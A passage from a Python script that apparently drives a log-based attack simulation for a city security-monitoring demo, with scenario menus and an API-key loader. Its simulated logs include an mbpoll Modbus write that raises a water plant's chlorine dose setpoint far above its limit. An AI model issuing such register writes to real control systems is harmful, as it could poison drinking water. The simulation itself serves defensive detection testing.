                    f'type=EXECVE msg=audit({time.time():.3f}:4230): uid=svc_backup exe=/usr/bin/mbpoll '
                    f'cmd="mbpoll -t 4 -r 21 10.60.0.10 980"', pid=False, pri=85)
            self.wait(0.8)
            b.write("scada-wtr-01", "modbusd",
                    f"fc=06 write single register unit=1 addr=40021 value=980 src={CORE_IP}")
            self.wait(1.0)
            b.write("scada-wtr-01", "plc",
                    "setpoint change tag=chlorine_dose old=1.20 new=9.80 max=4.00 unit=mg/L")
            self.wait(8)

            out("")
            out("  One attacker, one entry point (a camera), five city systems.", "cyan")
            out("  Open Recovery > Incident Story: one incident, the attack path, what to isolate,", "cyan")
            out("  and the restore order (power first, everything depends on it).", "cyan")
        except KeyboardInterrupt:
            out("Stopped by user", "yellow")
        finally:
            self.finish()

    def run_fault(self):
        self.start()
        try:
            self.info("Baseline, then a genuine non-attack fault")
            self.wait(8)
            self.sensor_fault(background=False)
            self.wait(10)
        except KeyboardInterrupt:
            pass
        finally:
            self.finish()


# ----------------------------------------------------------------------

def load_key():
    key = os.getenv("SIMULATION_API_KEY")
    env_path = ROOT / ".env"
    if not key and env_path.exists():
        for line in env_path.read_text().splitlines():
            k, _, v = line.partition("=")
            if k.strip() == "SIMULATION_API_KEY":
                key = v.strip()
    if not key:
        out("Missing SIMULATION_API_KEY (set it in this terminal like for uvicorn).", "red")
        sys.exit(1)
    return key


def main():
    parser = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    parser.add_argument("--scenario", choices=["full", "domino", "baseline", "fault"],
                        help="run without the menu")
    parser.add_argument("--speed", type=float, default=1.0,
                        help="time multiplier: 1 = about 3.5 minutes, 2 = twice as fast")
    parser.add_argument("--api", default="http://127.0.0.1:8000")
    parser.add_argument("--portal-port", type=int, default=8090)
    parser.add_argument("--quiet", action="store_true",
                        help="do not print every raw log line, only detections")
    parser.add_argument("--no-soc-login", action="store_true",
                        help="skip the real failed logins against /auth/login")
    parser.add_argument("--no-reset", action="store_true",
                        help="keep the current simulated city state")
    args = parser.parse_args()

    key = load_key()

    choice = args.scenario
    if not choice:
        out("\n=== SENTINELFLOW LOG-DRIVEN CITY ATTACK ===", "bold")
        out("1. Full multi-stage attack (with normal noise and one real fault)")
        out("2. Domino: the city falls in 5 steps (camera, server, lights, power, water) ~1.5 min")
        out("3. Normal city activity only (60s, should stay quiet)")
        out("4. Genuine fault only (sensor battery dies, not an attack)")
        out("5. Exit")
        picked = input("\nSelect scenario: ").strip()
        choice = {"1": "full", "2": "domino", "3": "baseline", "4": "fault"}.get(picked)
        if not choice:
            return
        sp = input(f"Speed [1 = real time, 2, 4] (Enter = {args.speed:g}): ").strip()
        if sp:
            try:
                args.speed = float(sp)
            except ValueError:
                pass

    scenario = Scenario(args, key)
    {"full": scenario.run_full,
     "domino": scenario.run_domino,
     "baseline": scenario.run_baseline,
     "fault": scenario.run_fault}[choice]()


if __name__ == "__main__":
    main()
